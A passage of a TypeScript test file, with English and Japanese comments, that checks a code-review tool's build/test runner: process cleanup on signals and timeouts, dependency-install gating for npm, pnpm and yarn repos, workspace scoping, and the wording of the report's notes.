          // Every one checked, so a miss kills the rest too (see `gone`).
          // すべてチェックするので、1 つ取り逃しても残りは kill される（`gone` 参照）。
          const missed: number[] = [];
          for (const pid of pids) if (!(await gone(pid))) missed.push(pid);
          expect(missed).toEqual([]);
        } finally {
          process.kill(-churn.pid!, 'SIGKILL');
        }
      },
    );

    // 【補足】終了ステータスを残さず死んだコマンドについて、シグナル名（signal）や起動失敗（spawnError）を記録すること。
    it('records how a command that left no exit status died', () => {
      const killed = run('kill -KILL $$', dir, 30_000);
      expect(killed.exitCode).toBeNull();
      expect(killed.signal).toBe('SIGKILL');
      expect(killed.spawnError).toBeUndefined();
      const unstartable = run('true', join(dir, 'missing'), 30_000);
      expect(unstartable.exitCode).toBeNull();
      expect(unstartable.spawnError).toBe('ENOENT');
      // The deadline's own kill is `timedOut`, not a spawn error.
      // 期限による kill 自体は `timedOut` であり、spawn エラーではない。
      const late = run('sleep 5', dir, 300);
      expect(late.timedOut).toBe(true);
      expect(late.spawnError).toBeUndefined();
      expect(run('exit 1', dir, 30_000).signal).toBeUndefined();
    });

    // 【補足】ラッパーシェルを挟んでも、コマンド自身の終了ステータス（最後のコマンドのもの）が保たれること。
    it("keeps the command's own exit status", () => {
      expect(run('exit 3', dir, 30_000).exitCode).toBe(3);
      expect(run('false; true', dir, 30_000).exitCode).toBe(0);
    });

    // 【補足】POSIX シェルはバックグラウンドジョブを SIGINT 無視で起動するが、INT の trap により
    // Ctrl+C（SIGINT）でも孫プロセスまで kill されること。
    it('kills it on an interrupt too, though the job started with SIGINT ignored', async () => {
      const pidFile = join(dir, 'pid');
      const shell = spawn(
        '/bin/sh',
        ['-c', REAPING_SHELL, 'sh', grandchild(pidFile)],
        { stdio: 'ignore' },
      );
      const pid = await pidIn(pidFile);
      shell.kill('SIGINT');
      const [code, signal] = await new Promise<[number | null, string | null]>(
        (res) => shell.on('exit', (c, sig) => res([c, sig])),
      );
      // The re-raised SIGINT kills the wrapper. bash before 5.0 exits 130 on
      // it instead — macOS's `/bin/sh` is bash 3.2, and an image that links
      // `sh` to bash 4 (CentOS 7's 4.2) does the same — so only there is 130
      // accepted; dash, busybox and bash 5 are held to dying of the signal.
      //
      // 日本語
      // 再送された SIGINT がラッパーを kill する。5.0 より前の bash は代わりに 130 で終了する —
      // macOS の `/bin/sh` は bash 3.2 で、`sh` を bash 4 にリンクしたイメージ（CentOS 7 の 4.2）も同様 —
      // なのでその場合に限り 130 を許容する。dash、busybox、bash 5 はシグナルで死ぬことを求める。
      const shBash = spawnSync('/bin/sh', ['-c', 'echo "${BASH_VERSINFO:-}"'], {
        encoding: 'utf8',
      }).stdout.trim();
      const oldBash = /^[1-4]$/.test(shBash);
      expect(signal ?? code).toBeOneOf(oldBash ? ['SIGINT', 130] : ['SIGINT']);
      expect(await gone(pid)).toBe(true);
    });

    it('installs its traps before it starts the command, and reads `$c`, never `$!`', () => {
      // A signal between the job's start and the traps would kill only the
      // shell and leave the job running. And zsh expands `$!` to 0 before
      // any job: a trap reading it could walk from pid 0, which is every
      // process on the machine.
      //
      // 日本語
      // ジョブの開始と trap 設定の間にシグナルが来ると、シェルだけが死んでジョブが走り続ける。
      // また zsh はジョブ開始前の `$!` を 0 に展開する: それを読む trap は pid 0 から走査しかねず、
      // それはマシン上の全プロセスになる。
      // 【補足】スクリプト文字列を静的に検査し、trap 2 行がジョブ起動行より前にあり `"$!"` を使わないことを確認する。
      const lines = REAPING_SHELL.split('\n');
      const job = lines.indexOf('( eval "$cmd" ) &');
      const traps = lines.flatMap((l, i) => (l.startsWith('trap ') ? [i] : []));
      expect(job).toBeGreaterThan(-1);
      expect(traps).toHaveLength(2);
      for (const i of traps) expect(i).toBeLessThan(job);
      expect(REAPING_SHELL).not.toContain('"$!"');
    });
  },
);

// 【補足】runBuildTest() 全体のテスト群。各テストは一時ディレクトリ root に package.json や
// ワークスペースを作り、writePlan() でプラン（変更ファイル一覧）を書き、runBuildTest() のレポートを検証する。
describe('runBuildTest', () => {
  let root: string;
  let planPath: string;

  // 【補足】`qwen review plan` が出力するプランファイルの最小形を書く（変更ファイルのパスだけを持つ）。
  const writePlan = (paths: string[]): void => {
    planPath = join(root, 'plan.json');
    writeFileSync(
      planPath,
      JSON.stringify({
        diffPathAbsolute: '/dev/null',
        files: paths.map((p) => ({ path: p, kind: 'source' })),
      }),
    );
  };

  // 【補足】root 配下の dir に package.json を作るヘルパー。
  const pkg = (dir: string, body: object): void => {
    mkdirSync(join(root, dir), { recursive: true });
    writeFileSync(join(root, dir, 'package.json'), JSON.stringify(body));
  };

  beforeEach(() => {
    root = mkdtempSync(join(tmpdir(), 'bt-'));
    // An npm repo (root `package-lock.json`) with a COMPLETE node_modules — the
    // `.package-lock.json` marker npm writes only when the tree is fully materialised
    // — so the install is skipped and no network is touched. (The install runs only
    // for an npm repo whose marker is missing; gating on the marker, not the bare
    // directory, is what stops a partial tree from being mistaken for a finished one.)
    //
    // 日本語
    // npm リポジトリ（ルートに `package-lock.json`）で、node_modules が「完全」— npm がツリーを完全に
    // 展開し終えたときにだけ書く `.package-lock.json` マーカーがある — な状態にする。これでインストールは
    // スキップされ、ネットワークには触れない。（インストールはマーカーが無い npm リポジトリでのみ実行される。
    // ディレクトリの有無ではなくマーカーで判定することで、途中までのツリーを完成品と誤認しない。）
    writeFileSync(join(root, 'package-lock.json'), '{}');
    mkdirSync(join(root, 'node_modules'), { recursive: true });
    writeFileSync(join(root, 'node_modules', '.package-lock.json'), '{}');
  });

  afterEach(() => {
    vi.restoreAllMocks();
    rmSync(root, { recursive: true, force: true });
  });

  it('treats a package.json with no build role as no npm project at all', () => {
    // Docs sites, husky, and lint configs put a script-less package.json in
    // repos with nothing npm can scope. It must not make npm apply, or such a
    // root would claim the selection away from a second adapter that could
    // have verified the diff.
    // The handoff note is still npm's precise one: the repo IS npm-shaped,
    // and naming why it cannot be scoped beats a generic "no project here".
    //
    // 日本語
    // ドキュメントサイト、husky、lint 設定などは、npm で範囲を絞れるものが何も無いリポジトリにスクリプトの無い
    // package.json を置く。それで npm が適用されてはならない。さもないとそのようなルートが、差分を検証できた
    // はずの別のアダプターから選択を奪ってしまう。
    // それでも引き渡し（hand-off）の注記は npm 固有の正確なものにする: リポジトリは npm の形をしており、
    // 範囲を絞れない理由を述べるほうが、汎用の「ここにはプロジェクトが無い」よりよい。
    writeFileSync(join(root, 'package.json'), JSON.stringify({ name: 'r' }));
    writePlan(['src/a.ts']);
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 5,
      install: false,
    });
    const st = statSync(root);
    expect(rep).toEqual({
      toolchain: 'unsupported',
      // The identity a future --resume verifies rides every adapter-routed
      // report; this plan carries no sha, so the root, the tree fingerprint
      // and the plan mtime do.
      //
      // 日本語
      // 将来の --resume が検証する同一性（identity）は、アダプター経由のすべてのレポートに付く。このプランは
      // sha を持たないので、ルート、ツリーの指紋（fingerprint）、プランの mtime がその役割を担う。
      run: {
        root,
        tree: { ino: st.ino, birth: Math.round(st.birthtimeMs) },
        plan: Math.round(statSync(planPath).mtimeMs),
      },
      affected: [],
      buildSet: [],
      widenedWith: [],
      install: null,
      build: [],
      test: [],
      ok: true,
      timedOut: [],
      note:
        'No npm package here to scope (no workspaces, and the root has no build/test ' +
        'script). Fall back to the build/test precedence in your brief — installing ' +
        'dependencies first — and give each command a deadline it can actually meet.',
      executionBoundary: {
        policy: 'off',
        prTrust: 'local-owner',
        executionClass: 'trusted-shared-kernel',
        backend: 'direct',
        escalationReasons: [],
        teardownStatus: 'not-applicable',
      },
    });
  });

  // 【補足】workspaces を宣言しているのに 1 つもパッケージに解決されない場合、その旨の注記が出ること。
  it('surfaces the declared-but-empty workspaces note when no adapter applies', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    writePlan(['src/a.ts']);
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 5,
      install: false,
    });
    expect(rep.toolchain).toBe('unsupported');
    expect(rep.note).toContain(
      'declares npm workspaces, but none resolve to a package',
    );
  });

  // 【補足】どのアダプターも当てはまらない（package.json すら無い）場合の汎用 unsupported レポート全体を固定する。
  it('keeps the complete generic unsupported report when no adapter applies', () => {
    writePlan(['src/a.java']);

    expect(
      runBuildTest({
        plan: planPath,
        worktree: root,
        timeout: 5,
        install: false,
      }),
    ).toEqual({
      toolchain: 'unsupported',
      affected: [],
      buildSet: [],
      widenedWith: [],
      install: null,
      build: [],
      test: [],
      ok: true,
      timedOut: [],
      note:
        'No supported npm project here to scope. Fall back to the ' +
        'build/test precedence in your brief — installing dependencies first — ' +
        'and give each command a deadline it can actually meet.',
      executionBoundary: {
        policy: 'off',
        prTrust: 'local-owner',
        executionClass: 'trusted-shared-kernel',
        backend: 'direct',
        escalationReasons: [],
        teardownStatus: 'not-applicable',
      },
    });
  });

  it('coerces fractional and zero deadlines at the spawn boundary', () => {
    // spawnSync validates `timeout` as an unsigned integer: a decimal
    // --timeout used to throw ERR_OUT_OF_RANGE out of the whole call (no
    // report, no --out file), and --timeout 0 armed no kill timer at all.
    //
    // 日本語
    // spawnSync は `timeout` を符号なし整数として検証する: 小数の --timeout は呼び出し全体から
    // ERR_OUT_OF_RANGE を投げ（レポートも --out ファイルも無し）、--timeout 0 は kill タイマーをまったく設定しなかった。
    pkg('.', { name: 'r', scripts: { test: 'vitest run' } });
    writePlan(['src/a.ts']);

    // 1.005s * 1000 = 1004.9999999999999 in IEEE-754: exactly the value
    // spawnSync rejects. 0.1 rounds to an integer and would mask the
    // regression; the explicit --budget keeps the wall-clock remainder
    // above the fractional deadline so it is the binding term.
    //
    // 日本語
    // 1.005 秒 * 1000 は IEEE-754 では 1004.9999999999999 になる: まさに spawnSync が拒否する値。
    // 0.1 だと丸めると整数になり回帰を隠してしまう。明示的な --budget により、経過時間の残りが小数の
    // 期限より大きく保たれ、期限側が効く項になる。
    const fractional = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 1.005,
      budget: 600,
      install: false,
    });
    expect(fractional.toolchain).toBe('npm');
    expect(fractional.test).toHaveLength(1);
    expect(fractional.test[0]?.deadlineMs).toBe(1005);

    // Same explicit budget: without it a zero --timeout also zeroes the
    // whole-call budget, and the run discloses instead of reaching the spawn
    // boundary this case is about.
    //
    // 日本語
    // 同じく明示的な予算: これが無いと --timeout 0 が呼び出し全体の予算もゼロにしてしまい、
    // このケースが対象とする spawn 境界に届く前に「開示（disclose）」で終わってしまう。
    const zero = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 0,
      budget: 600,
      install: false,
    });
    expect(zero.test[0]?.deadlineMs).toBe(1);
  });

  it('rejects non-finite --timeout and --budget with a descriptive error', () => {
    // yargs `type: 'number'` hands over NaN for `--timeout abc`; NaN
    // defeats every budget comparison and reaches spawnSync as an
    // invalid deadline — ERR_OUT_OF_RANGE with no report at all.
    //
    // 日本語
    // yargs の `type: 'number'` は `--timeout abc` に対して NaN を渡す。NaN はあらゆる予算比較を
    // 無効にし、不正な期限として spawnSync に届く — レポートが一切無いまま ERR_OUT_OF_RANGE になる。
    pkg('.', { name: 'r', scripts: { test: 'vitest run' } });
    writePlan(['src/a.ts']);

    expect(() =>
      runBuildTest({
        plan: planPath,
        worktree: root,
        timeout: Number.NaN,
        install: false,
      }),
    ).toThrow(/--timeout must be a finite number/);
    expect(() =>
      runBuildTest({
        plan: planPath,
        worktree: root,
        timeout: 60,
        budget: Number.POSITIVE_INFINITY,
        install: false,
      }),
    ).toThrow(/--budget must be a finite number/);
  });

  it('reports `unsupported` — not a false "nothing to build" — for an unmodeled glob', () => {
    // `packages/**` matches real paths that the walker cannot resolve, so a diff
    // inside it would otherwise yield an empty affected set and a confident green.
    //
    // 日本語
    // `packages/**` は実在するパスにマッチするがウォーカーはそれを解決できないため、その中の差分は
    // 影響集合が空になり、自信満々の緑（成功）になってしまう。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/**'] }),
    );
    mkdirSync(join(root, 'packages', 'a'), { recursive: true });
    writeFileSync(
      join(root, 'packages', 'a', 'package.json'),
      JSON.stringify({ name: '@x/a', scripts: { build: 'exit 0' } }),
    );
    writePlan(['packages/a/src/x.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 5,
      install: false,
    });
    expect(rep.toolchain).toBe('unsupported');
    // The unscopable npm half no longer applies at selection — but the repo
    // IS an npm project whose layout cannot be scoped, so the note is npm's
    // precise unmodeled-glob wording, not the generic "no project here".
    //
    // 日本語
    // 範囲を絞れない npm 側はもう選択時に適用されない — しかしリポジトリはレイアウトを絞れない npm
    // プロジェクト「である」ので、注記は汎用の「ここにはプロジェクトが無い」ではなく、npm 固有の正確な
    // 「モデル化していないグロブ」の文言になる。
    expect(rep.note).toContain(
      'uses a workspace glob shape this command does not model',
    );
    expect(rep.note).not.toContain('no package to build');
  });

  it('reinstalls when node_modules exists but is INCOMPLETE (no .package-lock.json)', () => {
    // A partial tree — left by a timed-out install here, or by the agent's own shell
    // kill one level up — has the directory but not npm's completeness marker. Gating
    // on the directory would skip the install and build against the partial tree.
    //
    // 日本語
    // 途中までのツリー — ここでのタイムアウトしたインストール、あるいは 1 段上のエージェント自身のシェルによる
    // kill が残したもの — はディレクトリはあるが npm の完了マーカーが無い。ディレクトリで判定すると
    // インストールをスキップし、途中のツリーに対してビルドしてしまう。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', { name: '@x/a', scripts: { build: 'exit 0' } });
    writePlan(['packages/a/src/x.ts']);
    // Bare node_modules, no marker — the beforeEach wrote both, so drop the marker.
    // マーカーの無い素の node_modules — beforeEach は両方書いたので、マーカーを削除する。
    rmSync(join(root, 'node_modules', '.package-lock.json'), { force: true });

    const calls: string[] = [];
    runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: true,
      exec: (command, cwd) => {
        calls.push(command);
        if (command.startsWith('npm ci')) {
          writeFileSync(join(cwd, 'node_modules', '.package-lock.json'), '{}');
        }
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });
    // The install ran despite the directory already existing.
    // ディレクトリがすでに存在していてもインストールが実行された。
    expect(calls.some((c) => c.startsWith('npm ci'))).toBe(true);
  });

  it("installs a pnpm repo with corepack pnpm, gated on pnpm's own marker", () => {
    // pnpm-lock.yaml alone — this repo's own shape once package-lock.json is
    // gone. The npm marker the beforeEach left must not pass for a pnpm tree.
    //
    // 日本語
    // pnpm-lock.yaml のみ — package-lock.json が無くなった後のこのリポジトリ自身の形。
    // beforeEach が残した npm のマーカーを pnpm のツリーの完成判定に使ってはならない。
    // 【補足】pnpm の完成マーカーは node_modules/.modules.yaml。exec 内でインストール時に書いて再現する。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    rmSync(join(root, 'package-lock.json'), { force: true });
    writeFileSync(join(root, 'pnpm-lock.yaml'), '');
    pkg('packages/a', { name: '@x/a', scripts: { build: 'exit 0' } });
    writePlan(['packages/a/src/x.ts']);

    const calls: string[] = [];
    const exec = (command: string, cwd: string): CommandResult => {
      calls.push(command);
      if (command.startsWith('corepack pnpm install')) {
        writeFileSync(join(cwd, 'node_modules', '.modules.yaml'), '');
      }
      return { command, exitCode: 0, seconds: 1, timedOut: false, output: '' };
    };
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: true,
      exec,
    });
    expect(calls[0]).toBe(
      'corepack pnpm install --frozen-lockfile --reporter=append-only',
    );
    expect(rep.install?.command).toBe(calls[0]);
    // Scripts still run through npm.
    // スクリプトは引き続き npm 経由で実行する。
    expect(rep.toolchain).toBe('npm');
    expect(calls.some((c) => c.startsWith('npm run build'))).toBe(true);

    // The next run finds the pnpm tree complete and does not reinstall.
    // 次の実行では pnpm のツリーが完成していると判断し、再インストールしない。
    calls.length = 0;
    runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: true,
      exec,
    });
    expect(calls.some((c) => c.includes('install'))).toBe(false);
  });

  it('builds and tests nothing for a LICENSE-only diff — the license family cannot fail a suite', () => {
    // A LICENSE edit outside every workspace cannot fail any suite, so
    // "nothing to run" is the honest answer, not a skipped step — and no
    // caveat: the scope misses nothing the workspaces could feel.
    //
    // 日本語
    // どのワークスペースにも属さない LICENSE の編集はどのスイートも失敗させ得ないので、
    // 「実行するものは無い」が正直な答えであり、スキップした手順ではない — そして注意書き（caveat）も無い:
    // このスコープはワークスペースが感知し得るものを何も見落としていない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { test: 'exit 0' },
      }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['LICENSE', 'legal/LICENSE.txt']);

    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 5,
      install: false,
      exec: (command) => {
        calls.push(command);
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });
    expect(rep.affected).toEqual([]);
    expect(calls).toEqual([]);
    expect(rep.ok).toBe(true);
    expect(rep.testScope).toEqual({ workspaces: [] });
    expect(rep.testScope?.caveat).toBeUndefined();
    expect(rep.note).toContain('no package to build');
    expect(rep.note).toContain('complete answer');
    // Not a probe: the stamp must not appear on an ordinary zero-affected run.
    // プローブではない: 通常の影響ゼロの実行にはこのスタンプが現れてはならない。
    expect(rep.buildOnly).toBeUndefined();

    // The probe stamp rides the zero-affected return too — this producer
    // path branches on buildOnly for its note but used to drop the stamp,
    // so a resumed probe report lost its probe answer.
    //
    // 日本語
    // プローブのスタンプは影響ゼロの return にも付く — この生成経路は注記のために buildOnly で分岐するのに、
    // 以前はスタンプを落としていたため、再開されたプローブのレポートがプローブとしての答えを失っていた。
    // 【補足】buildOnly はマージベース側ツリー（A/B 比較の基準）を作る「ビルドのみ」の実行。
    const probe = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 5,
      install: false,
      buildOnly: true,
      exec: (command) => {
        calls.push(command);
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });
    expect(probe.buildOnly).toBe(true);
  });

  it('runs nothing but discloses the caveat for out-of-workspace files that are not inert', () => {
    // README/AGENTS.md-class prose is NOT inert: this repo's own root
    // AGENTS.md is asserted on by packages/cli's load-rules.test.ts. There is
    // still nothing to run for an outside-only diff, but the report must not
    // certify a complete answer.
    //
    // 日本語
    // README/AGENTS.md の類いの文章は「無害（inert）」ではない: このリポジトリのルートの AGENTS.md は
    // packages/cli の load-rules.test.ts で検証されている。ワークスペース外だけの差分ならやはり実行するものは
    // 無いが、レポートが「完全な答え」と認定してはならない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { test: 'exit 0' },
      }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['README.md', 'AGENTS.md']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 5,
      install: false,
      exec: okExec,
    });
    expect(rep.build).toEqual([]);
    expect(rep.test).toEqual([]);
    expect(rep.ok).toBe(true);
    expect(rep.testScope?.workspaces).toEqual([]);
    expect(rep.testScope?.caveat).toContain('README.md');
    expect(rep.note).toContain('caveat');
    // The note embeds the caveat's substance, not just the word "caveat".
    // 注記には単語 "caveat" だけでなく、その中身も埋め込まれる。
    expect(rep.note).toContain('README.md');
    expect(rep.note).not.toContain('complete answer');
  });

  // 【補足】ワークスペース外のファイルがライセンス系だけなら、スコープは変更ワークスペースのまま注意書きも付かないこと。
  it('keeps a diff scoped — and caveat-free — when its only out-of-workspace files are the license family', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { test: 'exit 0' },
      }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/b', { name: '@x/b', scripts: { test: 'exit 0' } });
    pkg('packages/c', { name: '@x/c', scripts: { test: 'exit 0' } });
    writePlan(['packages/a/src/x.ts', 'LICENSE', 'NOTICES.txt']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.testScope).toEqual({ workspaces: ['packages/a'] });
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/a"',
    ]);
    expect(rep.ok).toBe(true);
  });

  // 【補足】README のような文章ファイルが混ざっても実行スコープは変わらないが、注記には注意書き（Caveat）が載ること。
  it('keeps a prose file riding along scoped, but the note carries the caveat', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { test: 'exit 0' },
      }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    pkg('packages/b', { name: '@x/b', scripts: { test: 'exit 0' } });
    pkg('packages/c', { name: '@x/c', scripts: { test: 'exit 0' } });
    writePlan(['packages/a/src/x.ts', 'README.md']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    expect(rep.testScope?.workspaces).toEqual(['packages/a']);
    expect(rep.testScope?.caveat).toContain('README.md');
    expect(rep.test.map((t) => t.command)).toEqual([
      'npm test --workspace="packages/a"',
    ]);
    expect(rep.note).toContain('Caveat:');
    // The note embeds the caveat's substance, not just the "Caveat:" label.
    // 注記には "Caveat:" というラベルだけでなく、注意書きの中身も埋め込まれる。
    expect(rep.note).toContain('README.md');
    expect(rep.ok).toBe(true);
  });

  // 【補足】変更ファイルが空のプランでは何も実行しないこと（全スイートを走らせても何も測れないため）。
  it('still runs nothing for an EMPTY diff — a full suite would measure nothing', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/*'],
        scripts: { test: 'exit 0' },
      }),
    );
    pkg('packages/a', { name: '@x/a', scripts: { build: 'exit 0' } });
    writePlan([]);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 5,
      install: false,
      exec: okExec,
    });
    expect(rep.build).toEqual([]);
    expect(rep.test).toEqual([]);
    expect(rep.ok).toBe(true);
    expect(rep.testScope).toEqual({ workspaces: [] });
    expect(rep.note).toContain('no test to run');
  });

  it('builds and tests a single-package npm repo (no `workspaces` field)', () => {
    // The most common npm repo shape. Without single-root support it would classify
    // as `unsupported` and get no npm build/test path at all.
    //
    // 日本語
    // 最も一般的な npm リポジトリの形。単一ルート対応が無いと `unsupported` と分類され、
    // npm のビルド/テスト経路がまったく得られない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'solo',
        scripts: { build: 'exit 0', test: 'exit 0' },
      }),
    );
    writePlan(['src/index.ts']);

    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => {
        calls.push(command);
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });
    expect(rep.toolchain).toBe('npm');
    expect(rep.affected).toEqual(['.']);
    expect(rep.buildSet).toEqual(['.']);
    // The root package takes NO `--workspace`.
    // ルートパッケージには `--workspace` を付けない。
    expect(calls).toContain('npm run build');
    expect(calls).toContain('npm test');
    expect(calls.some((c) => c.includes('--workspace'))).toBe(false);
    expect(rep.ok).toBe(true);
  });

  it('says no tests ran for a single-package repo whose root defines only a build script', () => {
    // The root's build runs, but with no test script nothing is executed —
    // the note must not claim the tests of the changed package ran and passed.
    //
    // 日本語
    // ルートのビルドは実行されるが、テストスクリプトが無いので何も実行されない —
    // 注記は「変更パッケージのテストが実行され成功した」と主張してはならない。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'solo', scripts: { build: 'exit 0' } }),
    );
    writePlan(['src/index.ts']);
    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) => {
        calls.push(command);
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });
    expect(rep.toolchain).toBe('npm');
    expect(rep.ok).toBe(true);
    expect(rep.test).toEqual([]);
    expect(rep.testScope).toBeUndefined();
    expect(rep.note).toContain('no tests ran');
    expect(rep.note).not.toContain('Everything passed');
    // The comment above claims the build runs — so witness it, not just the
    // note's wording: exactly the root's build, and nothing else, executed.
    //
    // 日本語
    // 上のコメントはビルドが実行されると主張している — だから注記の文言だけでなく実際に確かめる:
    // 実行されたのはルートのビルドちょうど 1 つで、他には何も無い。
    expect(calls).toEqual(['npm run build']);
  });

  // 【補足】build/test のどちらのスクリプトも無い単一パッケージは unsupported となり「Fall back」の案内が出ること。
  it('is `unsupported` for a single-package repo with no build/test script', () => {
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'solo', scripts: { lint: 'exit 0' } }),
    );
    writePlan(['src/index.ts']);
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 5,
      install: false,
    });
    expect(rep.toolchain).toBe('unsupported');
    expect(rep.note).toContain('Fall back');
  });

  it('does not run `npm ci` on a yarn/bun repo (no package-lock.json) with a tree', () => {
    // `workspaces` is also yarn/bun syntax; those write no `package-lock.json`, so
    // `npm ci` would fail-fast and mislabel a usable node_modules as a failed install.
    //
    // 日本語
    // `workspaces` は yarn/bun の構文でもある。それらは `package-lock.json` を書かないので、`npm ci` は
    // 即座に失敗し、使える node_modules を「インストール失敗」と誤ってラベル付けしてしまう。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    // Remove the npm lockfile the beforeEach wrote (and the completeness marker) —
    // this is a yarn/bun tree, present but not npm's.
    //
    // 日本語
    // beforeEach が書いた npm のロックファイル（と完成マーカー）を削除する —
    // これは yarn/bun のツリーで、存在はするが npm のものではない。
    rmSync(join(root, 'package-lock.json'), { force: true });
    rmSync(join(root, 'node_modules', '.package-lock.json'), { force: true });
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/a/src/x.ts']);

    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: true,
      exec: (command) => {
        calls.push(command);
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });
    // No `npm ci` — the existing tree is trusted; the build ran and passed.
    // `npm ci` は無し — 既存のツリーを信頼し、ビルドが実行されて成功した。
    expect(calls.some((c) => c.startsWith('npm ci'))).toBe(false);
    expect(rep.install).toBeNull();
    expect(rep.ok).toBe(true);
    expect(rep.build.length).toBeGreaterThan(0);
  });

  it('hands off (not a false green) when an affected dir maps to no package', () => {
    // A nested package listed before a `*` that also claims its parent segment: the
    // walker maps `packages/nested/pkg/...` to `packages/nested` (no package.json),
    // which would be dropped from the build set — zero commands, ok:true, "Everything
    // passed" — the confident false green. A sibling package keeps the package map
    // non-empty so this reaches the affected-dir guard, not the empty-packages one.
    //
    // 日本語
    // `*` より前に列挙された入れ子のパッケージで、`*` がその親セグメントも取ってしまう場合: ウォーカーは
    // `packages/nested/pkg/...` を `packages/nested`（package.json 無し）に対応付け、それはビルド集合から
    // 落とされる — コマンド 0 個、ok:true、"Everything passed" — という自信満々の偽の緑になる。
    // 兄弟パッケージを置いてパッケージマップを空にしないことで、空パッケージのガードではなく
    // 影響ディレクトリのガードに到達させる。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({
        name: 'r',
        workspaces: ['packages/nested/pkg', 'packages/*'],
      }),
    );
    pkg('packages/nested/pkg', {
      name: '@x/nested',
      scripts: { build: 'exit 1', test: 'exit 1' },
    });
    pkg('packages/sibling', { name: '@x/sib', scripts: { build: 'exit 0' } });
    writePlan(['packages/nested/pkg/src/x.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });
    // NOT a scoped `ok: true` over zero commands — it hands off instead.
    // コマンド 0 個に対する範囲付きの `ok: true` ではなく — 引き渡し（hand off）になる。
    expect(rep.toolchain).toBe('unsupported');
    expect(rep.note).toContain('map to no package');
    expect(rep.build).toEqual([]);
  });

  it('hands off a cold yarn repo (no install possible) instead of a false Critical', () => {
    // A review worktree is cold. `npm ci` cannot install a yarn repo, and building
    // against absent deps fails with `Cannot find module` in the PR's own files — the
    // false-Critical steer. So it hands off, naming the tool to install with.
    //
    // 日本語
    // レビュー用ワークツリーはコールド（未インストール）である。`npm ci` は yarn リポジトリをインストールできず、
    // 依存が無いままビルドすると PR 自身のファイルで `Cannot find module` が出て失敗する — 偽の Critical への誘導だ。
    // だから引き渡しを行い、インストールに使うべきツールを名指しする。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    rmSync(join(root, 'package-lock.json'), { force: true });
    rmSync(join(root, 'node_modules'), { recursive: true, force: true });
    writeFileSync(join(root, 'yarn.lock'), '');
    pkg('packages/a', { name: '@x/a', scripts: { build: 'exit 1' } });
    writePlan(['packages/a/src/x.ts']);

    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: true,
      exec: (command) => {
        calls.push(command);
        return {
          command,
